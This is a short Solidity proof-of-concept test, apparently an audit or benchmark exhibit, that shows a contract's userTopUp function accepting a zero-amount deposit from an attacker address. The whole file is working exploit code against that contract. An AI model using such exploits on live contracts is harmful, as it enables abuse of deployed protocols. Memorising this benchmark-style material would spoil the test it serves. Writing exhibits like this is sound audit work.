// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBAD);
        _attacker(attacker);

        // attacker holds a small amount and approves the protocol
        mockToken.mint(attacker, 1e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // first-ever top-up for this token, with zero amount
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.userTopUp.selector, address(mockToken), 0)
        );

        // vulnerability: zero-amount deposit accepted, seeding userTopUpMp for free
        assertTrue(ok, "zero-amount topUp rejected");
        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), 0, "state written with zero amount");
    }
}
